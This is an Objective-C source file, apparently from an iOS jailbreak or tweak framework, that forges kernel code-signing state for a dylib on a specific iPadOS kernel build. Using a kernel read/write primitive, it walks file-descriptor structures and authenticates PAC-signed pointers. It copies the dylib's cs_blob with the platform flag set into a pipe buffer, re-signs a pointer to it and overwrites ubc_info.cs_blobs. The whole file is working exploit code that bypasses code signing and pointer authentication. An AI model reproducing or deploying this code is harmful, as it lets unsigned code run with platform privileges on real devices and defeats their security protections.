#import "TCCSBlob.h"
#import "TCKernel.h"
#import "TCProcess.h"
#import "TCWatcher.h"
#import "krw.h"
#import "offsets_24a94425.h"
#import <errno.h>
#import <fcntl.h>
#import <mach/machine.h>
#import <mach-o/fat.h>
#import <mach-o/loader.h>
#import <stdlib.h>
#import <string.h>
#import <sys/mman.h>
#import <sys/stat.h>
#import <unistd.h>

#ifndef F_ADDFILESIGS_RETURN
#define F_ADDFILESIGS_RETURN 97
#endif

/*
 * XNU 24A446 / iPad14,6 layout. Each value was cross-checked against the
 * compiled com.apple.kernel code that accesses the field:
 *   proc.p_fd (inline filedesc) + filedesc.fd_ofiles  -> proc + 0xf8
 *       autda modifier address x0+0xf8, movk 0xac9d
 *   fileproc.fp_glob                                  -> fileproc + 0x10
 *       autda modifier address x0+0x10, movk 0x0c75
 *   fileglob.fg_data                                  -> fileglob + 0x38 (plain)
 *   vnode.vu_ubcinfo                                  -> vnode + 0x78
 *       autda modifier address x0+0x78, movk 0x22de
 *   ubc_info.cs_blobs                                 -> ubc_info + 0x50
 *       autda modifier address x0+0x50, movk 0x9627
 *   pipe.pipe_buffer.buffer                           -> pipe + 0x10
 *       autda modifier address x0+0x10, movk 0xab80
 * struct cs_blob is 0x100 bytes (ZONE_ID_CS_BLOB size in __BOOTDATA).
 */
enum {
    TCSProcPfdOfilesOffset = 0xF8,
    TCSFileprocFpGlobOffset = 0x10,
    TCSFileglobFgDataOffset = 0x38,
    TCSVnodeTypeOffset = 0x71,
    TCSVnodeVuUbcinfoOffset = 0x78,
    TCSUbcInfoCsBlobsOffset = 0x50,
    TCSPipeBufferOffset = 0x10,
    TCSPipeCntOffset = 0x0,
    TCSPipeSizeOffset = 0xC,
    TCSCsBlobFlagsOffset = 0x20,
    TCSCsBlobSignerTypeOffset = 0x24,
    TCSCsBlobMemSizeOffset = 0x40,
    TCSCsBlobMemKaddrOffset = 0x50,
    TCSCsBlobPlatformFlagsOffset = 0xDC,
    TCSCsBlobValidationCategoryOffset = 0xE0,
    TCSFakeBlobBytes = 0x100,
};

static const char *const kTCSDiscVnodeUbcinfo = "vnode.vu_ubcinfo";
static const char *const kTCSDiscUbcCsBlob = "ubc_info.cs_blob";
static const char *const kTCSDiscPipeBuffer = "pipe.buffer";
static const char *const kTCSDiscFdOfiles = "filedesc.fd_ofiles";
static const char *const kTCSDiscFpGlob = "fileproc.fp_glob";

static NSError *TCSError(NSInteger code, NSString *message) {
    return [NSError errorWithDomain:@"TweakCore.CSBlob" code:code
                           userInfo:@{NSLocalizedDescriptionKey:
                               message ?: @"cs_blob setup failed"}];
}

static void TCSLog(NSString *format, ...) {
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    TCTweakCoreWatcherLog(line);
}

#if defined(__arm64e__)
static uint64_t TCSPacda(uint64_t value, uint64_t modifier) {
    uint64_t result = 0;
    __asm__ volatile("mov x16, %1\n\t"
                     "mov x17, %2\n\t"
                     "pacda x16, x17\n\t"
                     "mov %0, x16\n\t"
                     : "=r"(result)
                     : "r"(value), "r"(modifier)
                     : "x16", "x17");
    return result;
}
static uint64_t TCSAutda(uint64_t value, uint64_t modifier) {
    uint64_t result = 0;
    __asm__ volatile("mov x16, %1\n\t"
                     "mov x17, %2\n\t"
                     "autda x16, x17\n\t"
                     "mov %0, x16\n\t"
                     : "=r"(result)
                     : "r"(value), "r"(modifier)
                     : "x16", "x17");
    return result;
}
#else
static uint64_t TCSPacda(uint64_t value, uint64_t modifier) {
    (void)modifier;
    return value;
}
static uint64_t TCSAutda(uint64_t value, uint64_t modifier) {
    (void)modifier;
    return value;
}
#endif

/* ptrauth_string_discriminator: SipHash-2-4 with the Clang constant seed. */
static uint64_t TCSRotl64(uint64_t x, int b) {
    return (x << b) | (x >> (64 - b));
}

static void TCSSipRound(uint64_t *v0, uint64_t *v1, uint64_t *v2, uint64_t *v3) {
    *v0 += *v1; *v1 = TCSRotl64(*v1, 13); *v1 ^= *v0; *v0 = TCSRotl64(*v0, 32);
    *v2 += *v3; *v3 = TCSRotl64(*v3, 16); *v3 ^= *v2;
    *v0 += *v3; *v3 = TCSRotl64(*v3, 21); *v3 ^= *v0;
    *v2 += *v1; *v1 = TCSRotl64(*v1, 17); *v1 ^= *v2; *v2 = TCSRotl64(*v2, 32);
}

static uint64_t TCSSipHash24(const uint8_t *msg, size_t len) {
    static const uint8_t seed[16] = {
        0xb5, 0xd4, 0xc9, 0xeb, 0x79, 0x10, 0x4a, 0x79,
        0x6f, 0xec, 0x8b, 0x1b, 0x42, 0x87, 0x81, 0xd4,
    };
    uint64_t k0 = 0, k1 = 0;
    for (int i = 0; i < 8; i++) {
        k0 |= (uint64_t)seed[i] << (8 * i);
        k1 |= (uint64_t)seed[8 + i] << (8 * i);
    }
    uint64_t v0 = 0x736f6d6570736575ULL ^ k0;
    uint64_t v1 = 0x646f72616e646f6dULL ^ k1;
    uint64_t v2 = 0x6c7967656e657261ULL ^ k0;
    uint64_t v3 = 0x7465646279746573ULL ^ k1;
    size_t i = 0;
    while (i + 8 <= len) {
        uint64_t m = 0;
        for (int j = 0; j < 8; j++) m |= (uint64_t)msg[i + j] << (8 * j);
        i += 8;
        v3 ^= m;
        TCSSipRound(&v0, &v1, &v2, &v3);
        TCSSipRound(&v0, &v1, &v2, &v3);
        v0 ^= m;
    }
    uint64_t b = (uint64_t)(len & 0xff) << 56;
    for (size_t j = 0; i + j < len; j++)
        b |= (uint64_t)msg[i + j] << (8 * j);
    v3 ^= b;
    TCSSipRound(&v0, &v1, &v2, &v3);
    TCSSipRound(&v0, &v1, &v2, &v3);
    v0 ^= b;
    v2 ^= 0xff;
    for (int r = 0; r < 4; r++) TCSSipRound(&v0, &v1, &v2, &v3);
    return v0 ^ v1 ^ v2 ^ v3;
}

static uint16_t TCSDisc(const char *string) {
    uint64_t hash = TCSSipHash24((const uint8_t *)string, strlen(string));
    return (uint16_t)((hash % 65535ULL) + 1ULL);
}

/* Same kernel-pointer predicate the Duo executor uses (42-bit VA layout,
 * tolerates a top-byte tag in bits 56..59). */
static BOOL TCSKernelPointer(uint64_t value) {
    uint64_t normalized = value | 0x0f00000000000000ULL;
    return value != 0 &&
        (normalized & 0xfffffc0000000000ULL) == 0xfffffc0000000000ULL &&
        (value & 0x20000000000ULL) != 0;
}

/* Canonical, untagged kernel VA used for KRW reads/writes and as base for
 * field addresses. Signed pointers carry their PAC in bits 48..63 and any
 * tag in bits 42..47; both are stripped and sign-extended from bit 41. */
static uint64_t TCSCanonicalize(uint64_t value) {
    uint64_t x = value & 0x3ffffffffffULL;
    if (x & 0x20000000000ULL) x |= ~0x3ffffffffffULL;
    return x;
}

/* Authenticates a ptrauth-signed pointer field. Returns the raw pointer value
 * the kernel itself would obtain (may still carry tag bits in 42..47); use
 * TCSCanonicalize() before handing an address to KRW. */
static uint64_t TCSAuthPointer(uint64_t signedValue, uint64_t fieldAddress,
                               uint16_t discriminator, NSString *label) {
    if (!signedValue) return 0;
    uint64_t modifier = (fieldAddress & 0x0000ffffffffffffULL) |
        ((uint64_t)discriminator << 48);
    uint64_t authed = TCSAutda(signedValue, modifier);
    uint64_t canonical = TCSCanonicalize(signedValue);
    if (!TCSKernelPointer(authed)) {
        TCSLog(@"CSBLOB auth %@ mismatch signed=0x%llx authed=0x%llx canon=0x%llx disc=0x%x",
               label, (unsigned long long)signedValue,
               (unsigned long long)authed, (unsigned long long)canonical,
               discriminator);
        return TCSKernelPointer(canonical) ? canonical : 0;
    }
    if (authed != canonical) {
        TCSLog(@"CSBLOB auth %@ tagged signed=0x%llx authed=0x%llx canon=0x%llx",
               label, (unsigned long long)signedValue,
               (unsigned long long)authed, (unsigned long long)canonical);
    }
    return authed;
}

static BOOL TCSRead(TCKernel *kernel, uint64_t address, void *buffer,
                    size_t size, NSString *label) {
    uint64_t krwAddress = TCSCanonicalize(address);
    if ([kernel readAddress:krwAddress buffer:buffer size:size]) return YES;
    usleep(5000);
    if ([kernel readAddress:krwAddress buffer:buffer size:size]) return YES;
    TCSLog(@"CSBLOB read failed %@ addr=0x%llx size=%zu err=%@",
           label, (unsigned long long)krwAddress, size,
           krw_last_error() ?: @"unknown");
    return NO;
}

static BOOL TCSRead64(TCKernel *kernel, uint64_t address, uint64_t *value,
                      NSString *label) {
    return TCSRead(kernel, address, value, sizeof(*value), label);
}

/* ------------------------------------------------------------------ */
/* Mach-O code signature locator                                       */
/* ------------------------------------------------------------------ */

static uint32_t TCSReadBE32(const uint8_t *p) {
    return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) |
           ((uint32_t)p[2] << 8) | (uint32_t)p[3];
}

static uint64_t TCSReadBE64(const uint8_t *p) {
    return ((uint64_t)TCSReadBE32(p) << 32) | TCSReadBE32(p + 4);
}

static BOOL TCSLocateCodeSignature(int fd, off_t *sliceOut,
                                   uint32_t *dataOffOut, uint32_t *dataSizeOut) {
    uint8_t head[8] = {0};
    if (pread(fd, head, sizeof(head), 0) != (ssize_t)sizeof(head)) return NO;
    uint64_t sliceOffset = 0;
    if (head[0] == 0xcf && head[1] == 0xfa && head[2] == 0xed && head[3] == 0xfe) {
        sliceOffset = 0;
    } else if (head[0] == 0xca && head[1] == 0xfe && head[2] == 0xba &&
               (head[3] == 0xbe || head[3] == 0xbf)) {
        BOOL is64 = head[3] == 0xbf;
        uint32_t nfat = TCSReadBE32(head + 4);
        if (nfat == 0 || nfat > 32) return NO;
        size_t entrySize = is64 ? 32 : 20;
        uint8_t table[32 * 32] = {0};
        if (pread(fd, table, (off_t)(nfat * entrySize), 8) != (ssize_t)(nfat * entrySize))
            return NO;
        BOOL found = NO;
        for (uint32_t i = 0; i < nfat; i++) {
            const uint8_t *e = table + i * entrySize;
            uint32_t cputype = TCSReadBE32(e);
            uint64_t offset = is64 ? TCSReadBE64(e + 8) : TCSReadBE32(e + 8);
            if (cputype == CPU_TYPE_ARM64) {
                sliceOffset = offset;
                found = YES;
                break;
            }
        }
        if (!found) return NO;
    } else {
        return NO;
    }

    uint8_t mh[32] = {0};
    if (pread(fd, mh, sizeof(mh), (off_t)sliceOffset) != (ssize_t)sizeof(mh))
        return NO;
    if (mh[0] != 0xcf || mh[1] != 0xfa || mh[2] != 0xed || mh[3] != 0xfe)
        return NO;
    uint32_t ncmds = 0, sizeofcmds = 0;
    memcpy(&ncmds, mh + 16, 4);
    memcpy(&sizeofcmds, mh + 20, 4);
    if (ncmds == 0 || ncmds > 4096 || sizeofcmds == 0 || sizeofcmds > 0x100000)
        return NO;
    uint8_t *cmds = calloc(1, sizeofcmds);
    if (!cmds) return NO;
    if (pread(fd, cmds, sizeofcmds, (off_t)sliceOffset + 32) != (ssize_t)sizeofcmds) {
        free(cmds);
        return NO;
    }
    BOOL found = NO;
    uint32_t offset = 0;
    for (uint32_t i = 0; i < ncmds && offset + 8 <= sizeofcmds; i++) {
        uint32_t cmd = 0, cmdsize = 0;
        memcpy(&cmd, cmds + offset, 4);
        memcpy(&cmdsize, cmds + offset + 4, 4);
        if (cmdsize < 8 || offset + cmdsize > sizeofcmds) break;
        if (cmd == LC_CODE_SIGNATURE && cmdsize >= sizeof(struct linkedit_data_command)) {
            struct linkedit_data_command lc = {0};
            memcpy(&lc, cmds + offset, sizeof(lc));
            *sliceOut = (off_t)sliceOffset;
            *dataOffOut = lc.dataoff;
            *dataSizeOut = lc.datasize;
            found = YES;
            break;
        }
        offset += cmdsize;
    }
    free(cmds);
    return found;
}

/* ------------------------------------------------------------------ */
/* Kernel object chain                                                 */
/* ------------------------------------------------------------------ */

typedef struct {
    uint64_t ofiles;
    uint64_t fileproc;
    uint64_t fileglob;
    uint64_t data;
} TCFdChain;

static BOOL TCSReadFdChain(TCKernel *kernel, uint64_t proc, int fd,
                           TCFdChain *out, NSString *tag) {
    memset(out, 0, sizeof(*out));
    uint64_t ofilesField = proc + TCSProcPfdOfilesOffset;
    uint64_t ofilesSigned = 0;
    if (!TCSRead64(kernel, ofilesField, &ofilesSigned,
                   [tag stringByAppendingString:@" fd_ofiles"])) return NO;
    uint16_t discOfiles = TCSDisc(kTCSDiscFdOfiles);
    uint64_t ofiles = TCSAuthPointer(ofilesSigned, ofilesField, discOfiles,
                                     @"filedesc.fd_ofiles");
    if (!ofiles) return NO;
    out->ofiles = ofiles;

    uint64_t fpRaw = 0;
    if (!TCSRead64(kernel, ofiles + (uint64_t)fd * 8, &fpRaw,
                   [tag stringByAppendingString:@" ofiles[fd]"])) return NO;
    uint64_t fileproc = fpRaw;
    if (!TCSKernelPointer(TCSCanonicalize(fileproc))) {
        TCSLog(@"CSBLOB %@ fd=%d bad fileproc=0x%llx",
               tag, fd, (unsigned long long)fileproc);
        return NO;
    }
    out->fileproc = fileproc;

    uint64_t globField = fileproc + TCSFileprocFpGlobOffset;
    uint64_t globSigned = 0;
    if (!TCSRead64(kernel, globField, &globSigned,
                   [tag stringByAppendingString:@" fp_glob"])) return NO;
    uint64_t fg = TCSAuthPointer(globSigned, globField, TCSDisc(kTCSDiscFpGlob),
                                 @"fileproc.fp_glob");
    if (!fg) return NO;
    out->fileglob = fg;

    uint64_t dataRaw = 0;
    if (!TCSRead64(kernel, fg + TCSFileglobFgDataOffset, &dataRaw,
                   [tag stringByAppendingString:@" fg_data"])) return NO;
    if (!TCSKernelPointer(TCSCanonicalize(dataRaw))) {
        TCSLog(@"CSBLOB %@ fd=%d bad fg_data=0x%llx",
               tag, fd, (unsigned long long)dataRaw);
        return NO;
    }
    out->data = dataRaw;
    return YES;
}

/* ------------------------------------------------------------------ */
/* Install / restore state                                             */
/* ------------------------------------------------------------------ */

typedef struct {
    BOOL installed;
    int dylibFd;
    int pipeRead;
    int pipeWrite;
    void *mapping;
    size_t mappingSize;
    uint64_t proc;
    uint64_t vnode;
    uint64_t ubcInfo;
    uint64_t realBlob;
    uint64_t fakeBlob;
    uint64_t fieldAddress;   /* canonical KRW address of ubc_info.cs_blobs */
    uint64_t oldSigned;
    uint64_t newSigned;
    uint16_t csBlobDisc;
} TCCSBlobState;

static TCCSBlobState gCSBlob;

static void TCSCloseDescriptors(void) {
    if (gCSBlob.mapping && gCSBlob.mapping != MAP_FAILED) {
        munmap(gCSBlob.mapping, gCSBlob.mappingSize);
    }
    gCSBlob.mapping = NULL;
    gCSBlob.mappingSize = 0;
    if (gCSBlob.pipeRead >= 0) close(gCSBlob.pipeRead);
    if (gCSBlob.pipeWrite >= 0) close(gCSBlob.pipeWrite);
    if (gCSBlob.dylibFd >= 0) close(gCSBlob.dylibFd);
    gCSBlob.pipeRead = -1;
    gCSBlob.pipeWrite = -1;
    gCSBlob.dylibFd = -1;
}

void TCCSBlobRestore(void) {
    if (!gCSBlob.installed) {
        TCSCloseDescriptors();
        memset(&gCSBlob, 0, sizeof(gCSBlob));
        gCSBlob.dylibFd = gCSBlob.pipeRead = gCSBlob.pipeWrite = -1;
        return;
    }
    TCKernel *kernel = TCKernel.shared;
    BOOL restored = NO;
    BOOL stillPointsToFake = NO;
    if (kernel.ready && gCSBlob.fieldAddress) {
        uint64_t current = 0;
        if (TCSRead64(kernel, gCSBlob.fieldAddress, &current,
                      @"cs_blobs restore read")) {
            if (current == gCSBlob.newSigned) {
                BOOL wrote = [kernel write64:gCSBlob.fieldAddress
                                       value:gCSBlob.oldSigned observed:NO];
                uint64_t verify = 0;
                BOOL readBack = TCSRead64(kernel, gCSBlob.fieldAddress, &verify,
                                          @"cs_blobs restore verify");
                restored = wrote && readBack && verify == gCSBlob.oldSigned;
                stillPointsToFake = !restored;
            } else if (current == gCSBlob.oldSigned) {
                restored = YES;
            } else {
                TCSLog(@"CSBLOB restore skipped: field=0x%llx unexpected=0x%llx "
                       @"old=0x%llx new=0x%llx",
                       (unsigned long long)gCSBlob.fieldAddress,
                       (unsigned long long)current,
                       (unsigned long long)gCSBlob.oldSigned,
                       (unsigned long long)gCSBlob.newSigned);
            }
        } else {
            stillPointsToFake = YES;
        }
    }
    TCSLog(@"CSBLOB restore %@ field=0x%llx old=0x%llx still_fake=%d",
           restored ? @"OK" : @"FAILED",
           (unsigned long long)gCSBlob.fieldAddress,
           (unsigned long long)gCSBlob.oldSigned, stillPointsToFake);
    gCSBlob.installed = NO;
    if (stillPointsToFake) {
        /* Never free the pipe buffer the kernel may still dereference. */
        TCSLog(@"CSBLOB quarantine: leaking pipe/fd state to avoid UAF");
    } else {
        TCSCloseDescriptors();
    }
    memset(&gCSBlob, 0, sizeof(gCSBlob));
    gCSBlob.dylibFd = gCSBlob.pipeRead = gCSBlob.pipeWrite = -1;
}

static BOOL TCSFail(NSError **error, NSInteger code, NSString *message) {
    TCSLog(@"CSBLOB FAILED: %@", message);
    if (error) *error = TCSError(code, message);
    TCSCloseDescriptors();
    memset(&gCSBlob, 0, sizeof(gCSBlob));
    gCSBlob.dylibFd = gCSBlob.pipeRead = gCSBlob.pipeWrite = -1;
    return NO;
}

BOOL TCCSBlobPrepareFakePlatformForDylib(NSString *path,
                                         NSString **summaryOut,
                                         NSError **error) {
    if (gCSBlob.installed) TCCSBlobRestore();
    memset(&gCSBlob, 0, sizeof(gCSBlob));
    gCSBlob.dylibFd = gCSBlob.pipeRead = gCSBlob.pipeWrite = -1;

    TCKernel *kernel = TCKernel.shared;
    if (!kernel.ready) return TCSFail(error, 1, @"KRW is not ready");
    if (!path.length) return TCSFail(error, 2, @"empty dylib path");

    uint16_t discVnode = TCSDisc(kTCSDiscVnodeUbcinfo);
    uint16_t discCsBlob = TCSDisc(kTCSDiscUbcCsBlob);
    uint16_t discPipe = TCSDisc(kTCSDiscPipeBuffer);
    gCSBlob.csBlobDisc = discCsBlob;
    TCSLog(@"CSBLOB discs vnode=0x%x cs_blob=0x%x pipe=0x%x ofiles=0x%x fp_glob=0x%x",
           discVnode, discCsBlob, discPipe, TCSDisc(kTCSDiscFdOfiles),
           TCSDisc(kTCSDiscFpGlob));
    if (discVnode != 0x22de || discCsBlob != 0x9627 || discPipe != 0xab80) {
        return TCSFail(error, 3, @"ptrauth discriminator implementation mismatch");
    }

    int fd = open(path.fileSystemRepresentation, O_RDONLY);
    if (fd < 0) {
        return TCSFail(error, 4, [NSString stringWithFormat:
            @"open %@ failed: %s", path, strerror(errno)]);
    }
    gCSBlob.dylibFd = fd;
    struct stat st = {0};
    if (fstat(fd, &st) != 0) {
        return TCSFail(error, 5, [NSString stringWithFormat:
            @"fstat failed: %s", strerror(errno)]);
    }

    off_t sliceOffset = 0;
    uint32_t sigDataOff = 0, sigDataSize = 0;
    if (!TCSLocateCodeSignature(fd, &sliceOffset, &sigDataOff, &sigDataSize)) {
        return TCSFail(error, 6, @"could not locate LC_CODE_SIGNATURE");
    }
    TCSLog(@"CSBLOB dylib=%@ size=%lld slice=0x%llx sig=0x%x+0x%x",
           path.lastPathComponent, (long long)st.st_size,
           (long long)sliceOffset, sigDataOff, sigDataSize);

    size_t mapLen = (size_t)((st.st_size < 0x4000) ? st.st_size : 0x4000);
    if (mapLen > 0) {
        void *mapping = mmap(NULL, mapLen, PROT_READ, MAP_PRIVATE, fd, 0);
        if (mapping == MAP_FAILED) {
            TCSLog(@"CSBLOB mmap failed errno=%d (%s)", errno, strerror(errno));
        } else {
            gCSBlob.mapping = mapping;
            gCSBlob.mappingSize = mapLen;
        }
    }
    usleep(20000);

    struct {
        off_t fs_file_start;
        uint64_t fs_blob_start;
        size_t fs_blob_size;
        uint64_t pad[5];
    } fsig;
    memset(&fsig, 0, sizeof(fsig));
    fsig.fs_file_start = sliceOffset;
    fsig.fs_blob_start = (uint64_t)sigDataOff;
    fsig.fs_blob_size = sigDataSize;
    errno = 0;
    int addRet = fcntl(fd, F_ADDFILESIGS_RETURN, &fsig);
    int addErrno = errno;
    TCSLog(@"CSBLOB F_ADDFILESIGS_RETURN rc=%d errno=%d end_offset=0x%llx",
           addRet, addErrno, (unsigned long long)fsig.fs_file_start);
    if (addRet != 0) {
        return TCSFail(error, 7, [NSString stringWithFormat:
            @"F_ADDFILESIGS_RETURN failed rc=%d errno=%d (%s)",
            addRet, addErrno, strerror(addErrno)]);
    }

    TCProcessInfo *selfInfo = [TCProcess.shared processForPID:getpid()];
    if (!selfInfo || !selfInfo.procAddress) {
        return TCSFail(error, 8, @"could not resolve own proc");
    }
    uint64_t proc = selfInfo.procAddress;
    gCSBlob.proc = proc;

    TCFdChain dylibChain = {0};
    if (!TCSReadFdChain(kernel, proc, fd, &dylibChain, @"dylib")) {
        return TCSFail(error, 9, @"dylib fd chain walk failed");
    }
    uint64_t vnode = dylibChain.data;
    uint8_t vtype = 0;
    if (!TCSRead(kernel, vnode + TCSVnodeTypeOffset, &vtype, 1, @"v_type")) {
        return TCSFail(error, 10, @"vnode v_type read failed");
    }
    if (vtype != 1) { /* VREG */
        return TCSFail(error, 11, [NSString stringWithFormat:
            @"dylib vnode has type %u (expected VREG)", vtype]);
    }
    gCSBlob.vnode = vnode;

    uint64_t uipRaw = 0;
    if (!TCSRead64(kernel, vnode + TCSVnodeVuUbcinfoOffset, &uipRaw,
                   @"vnode.vu_ubcinfo")) {
        return TCSFail(error, 12, @"vnode v_ubcinfo read failed");
    }
    uint64_t ubcInfo = TCSAuthPointer(uipRaw, vnode + TCSVnodeVuUbcinfoOffset,
                                      discVnode, @"vnode.vu_ubcinfo");
    if (!ubcInfo) {
        return TCSFail(error, 13, [NSString stringWithFormat:
            @"vnode v_ubcinfo authentication failed raw=0x%llx",
            (unsigned long long)uipRaw]);
    }
    gCSBlob.ubcInfo = ubcInfo;

    uint64_t csField = ubcInfo + TCSUbcInfoCsBlobsOffset;
    uint64_t blobSigned = 0;
    if (!TCSRead64(kernel, csField, &blobSigned, @"ubc_info.cs_blobs")) {
        return TCSFail(error, 14, @"ubc_info cs_blobs read failed");
    }
    uint64_t realBlob = TCSAuthPointer(blobSigned, csField, discCsBlob,
                                       @"ubc_info.cs_blobs");
    if (!realBlob) {
        return TCSFail(error, 15, [NSString stringWithFormat:
            @"ubc_info cs_blobs is not a valid blob (raw=0x%llx)",
            (unsigned long long)blobSigned]);
    }
    gCSBlob.realBlob = realBlob;

    uint8_t real[TCSFakeBlobBytes];
    memset(real, 0, sizeof(real));
    if (!TCSRead(kernel, realBlob, real, sizeof(real), @"real cs_blob")) {
        return TCSFail(error, 16, @"real cs_blob read failed");
    }
    uint32_t blobFlags = 0, signerType = 0;
    uint64_t memSize = 0, memKaddr = 0;
    uint32_t category = 0;
    memcpy(&blobFlags, real + TCSCsBlobFlagsOffset, 4);
    memcpy(&signerType, real + TCSCsBlobSignerTypeOffset, 4);
    memcpy(&memSize, real + TCSCsBlobMemSizeOffset, 8);
    memcpy(&memKaddr, real + TCSCsBlobMemKaddrOffset, 8);
    memcpy(&category, real + TCSCsBlobValidationCategoryOffset, 4);
    uint8_t platformByte = real[TCSCsBlobPlatformFlagsOffset];
    TCSLog(@"CSBLOB real blob=0x%llx flags=0x%x signer=%u mem=0x%llx/0x%llx "
           @"platformByte=0x%x category=%u",
           (unsigned long long)realBlob, blobFlags, signerType,
           (unsigned long long)memSize, (unsigned long long)memKaddr,
           (unsigned)platformByte, category);

    uint8_t fake[TCSFakeBlobBytes];
    memcpy(fake, real, sizeof(fake));
    fake[TCSCsBlobPlatformFlagsOffset] = (uint8_t)(platformByte | 0x01);

    int pfd[2] = {-1, -1};
    if (pipe(pfd) != 0) {
        return TCSFail(error, 17, [NSString stringWithFormat:
            @"pipe() failed: %s", strerror(errno)]);
    }
    gCSBlob.pipeRead = pfd[0];
    gCSBlob.pipeWrite = pfd[1];
    ssize_t written = write(pfd[1], fake, sizeof(fake));
    if (written != (ssize_t)sizeof(fake)) {
        return TCSFail(error, 18, [NSString stringWithFormat:
            @"pipe write returned %zd (errno=%d)", written, errno]);
    }
    usleep(20000);

    TCFdChain pipeChain = {0};
    if (!TCSReadFdChain(kernel, proc, pfd[1], &pipeChain, @"pipe")) {
        return TCSFail(error, 19, @"pipe fd chain walk failed");
    }
    uint64_t pipeStruct = pipeChain.data;
    uint32_t pipeCnt = 0, pipeSize = 0;
    if (!TCSRead(kernel, pipeStruct + TCSPipeCntOffset, &pipeCnt, 4, @"pipe cnt") ||
        !TCSRead(kernel, pipeStruct + TCSPipeSizeOffset, &pipeSize, 4, @"pipe size")) {
        return TCSFail(error, 20, @"pipe fields read failed");
    }
    TCSLog(@"CSBLOB pipe=0x%llx cnt=%u size=%u",
           (unsigned long long)pipeStruct, pipeCnt, pipeSize);
    if (pipeCnt != (uint32_t)sizeof(fake) || pipeSize < sizeof(fake)) {
        return TCSFail(error, 21, [NSString stringWithFormat:
            @"unexpected pipe state cnt=%u size=%u", pipeCnt, pipeSize]);
    }

    uint64_t bufferField = pipeStruct + TCSPipeBufferOffset;
    uint64_t bufferSigned = 0;
    if (!TCSRead64(kernel, bufferField, &bufferSigned, @"pipe.buffer")) {
        return TCSFail(error, 22, @"pipe buffer pointer read failed");
    }
    uint64_t fakeBlob = TCSAuthPointer(bufferSigned, bufferField, discPipe,
                                       @"pipe.buffer");
    if (!fakeBlob) {
        return TCSFail(error, 23, [NSString stringWithFormat:
            @"pipe buffer pointer authentication failed raw=0x%llx",
            (unsigned long long)bufferSigned]);
    }
    uint8_t check[16] = {0};
    if (!TCSRead(kernel, fakeBlob, check, sizeof(check), @"pipe buffer content")) {
        return TCSFail(error, 24, @"pipe buffer content read failed");
    }
    if (memcmp(check, fake, sizeof(check)) != 0) {
        return TCSFail(error, 25, @"pipe buffer content mismatch");
    }
    gCSBlob.fakeBlob = fakeBlob;

    uint64_t modifier = (csField & 0x0000ffffffffffffULL) |
        ((uint64_t)discCsBlob << 48);
    uint64_t newSigned = TCSPacda(fakeBlob, modifier);
    uint64_t selfCheck = TCSAutda(newSigned, modifier);
    if (selfCheck != fakeBlob) {
        return TCSFail(error, 26, [NSString stringWithFormat:
            @"pacda/autda self-check failed in=0x%llx out=0x%llx signed=0x%llx",
            (unsigned long long)fakeBlob, (unsigned long long)selfCheck,
            (unsigned long long)newSigned]);
    }

    uint64_t fieldKrW = TCSCanonicalize(csField);
    gCSBlob.fieldAddress = fieldKrW;
    gCSBlob.oldSigned = blobSigned;
    gCSBlob.newSigned = newSigned;
    BOOL wrote = [kernel write64:fieldKrW value:newSigned observed:NO];
    uint64_t verify = 0;
    BOOL readBack = TCSRead64(kernel, fieldKrW, &verify, @"cs_blobs verify");
    if (!wrote || !readBack || verify != newSigned) {
        return TCSFail(error, 27, [NSString stringWithFormat:
            @"cs_blobs write failed wrote=%d readBack=%d verify=0x%llx",
            wrote, readBack, (unsigned long long)verify]);
    }
    gCSBlob.installed = YES;

    NSString *summary = [NSString stringWithFormat:
        @"vnode=0x%llx ubi=0x%llx real=0x%llx fake=0x%llx signed=0x%llx "
        @"category=%u platformByte=0x%x",
        (unsigned long long)TCSCanonicalize(vnode),
        (unsigned long long)TCSCanonicalize(ubcInfo),
        (unsigned long long)TCSCanonicalize(realBlob),
        (unsigned long long)TCSCanonicalize(fakeBlob),
        (unsigned long long)newSigned, category, (unsigned)platformByte];
    if (summaryOut) *summaryOut = summary;
    TCSLog(@"CSBLOB installed %@", summary);
    if (error) *error = nil;
    return YES;
}
